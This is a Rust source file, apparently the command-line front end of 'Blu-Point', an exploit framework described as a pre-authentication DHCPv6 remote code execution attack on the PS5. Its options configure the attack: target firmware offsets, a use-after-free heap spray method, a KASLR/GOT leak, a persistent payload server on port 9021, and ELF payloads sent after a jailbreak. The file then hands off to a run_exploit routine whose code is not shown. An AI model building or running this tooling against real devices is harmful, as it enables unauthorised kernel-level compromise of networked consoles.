use anyhow::{Context, Result};
use clap::Parser;
use tracing::{info, warn};

use blu_point::exploit::{run_exploit, ExploitConfig};
use blu_point::firmware::{Firmware, FirmwareVersion};

#[derive(Parser)]
#[command(name = "blu-point")]
#[command(version)]
#[command(about = "Blu-Point - PS5 DHCPv6 pre-auth RCE framework")]
struct Cli {
    #[arg(long, default_value = "eth0", help = "Network interface name")]
    iface: String,

    #[arg(long, help = "Interface index (bypasses name resolution)")]
    ifindex: Option<u32>,

    #[arg(long, default_value = "13.20", help = "Target firmware version")]
    firmware: String,

    #[arg(long, default_value_t = 4, help = "RA broadcast interval (seconds)")]
    ra_interval: u32,

    #[arg(long, help = "Stop after GOT leak")]
    dry_run: bool,

    #[arg(long, help = "Kernel base address (hex, overrides KASLR leak)")]
    kernel_base: Option<String>,

    #[arg(long, default_value = "relapse", help = "Payload name")]
    payload: String,

    #[arg(short, long, action = clap::ArgAction::Count, help = "Verbosity (-v, -vv)")]
    verbose: u8,

    #[arg(long, value_parser = ["aio", "sendmsg"], help = "Force UAF spray method")]
    spray_mode: Option<String>,

    #[arg(long, help = "Persistent server mode (port 9021)")]
    forever: bool,

    #[arg(long, help = "List supported firmware versions")]
    list_firmware: bool,

    #[arg(long, action = clap::ArgAction::Append, value_name = "ELF",
          help = "ELF payload to send after jailbreak (repeatable, sent in order)")]
    send: Vec<String>,
}

fn main() -> Result<()> {
    let cli = Cli::parse();

    tracing_subscriber::fmt()
        .with_env_filter(match cli.verbose {
            0 => "blu_point=info",
            1 => "blu_point=debug",
            _ => "blu_point=trace",
        })
        .init();

    if cli.list_firmware {
        println!("Supported firmware versions:");
        for v in Firmware::supported_versions() {
            let status = if Firmware::new(v).is_some() {
                "OK"
            } else {
                "partial"
            };
            println!("  {v}  [{status}]");
        }
        return Ok(());
    }

    let fw_version = FirmwareVersion::parse(&cli.firmware)
        .with_context(|| format!("Invalid firmware version: {}", cli.firmware))?;

    let fw = Firmware::new(fw_version)
        .with_context(|| format!("No offsets for firmware {fw_version}"))?;

    let kernel_base = cli.kernel_base.as_deref().map(|s| {
        let s = s.strip_prefix("0x").unwrap_or(s);
        u64::from_str_radix(s, 16).expect("Invalid kernel base hex value")
    });

    info!(
        "Blu-Point v{} - PS5 DHCPv6 Pre-Auth RCE",
        env!("CARGO_PKG_VERSION")
    );
    info!("Firmware {} | payload: {}", fw.version, cli.payload);

    if cli.dry_run {
        warn!("Dry-run mode: will stop after GOT leak");
    }

    let config = ExploitConfig {
        iface: cli.iface,
        ifindex: cli.ifindex,
        firmware: fw,
        ra_interval: cli.ra_interval,
        dry_run: cli.dry_run,
        kernel_base,
        payload: cli.payload,
        verbose: cli.verbose,
        spray_mode: cli.spray_mode,
        forever: cli.forever,
        send: cli.send,
    };

    run_exploit(&config)
}
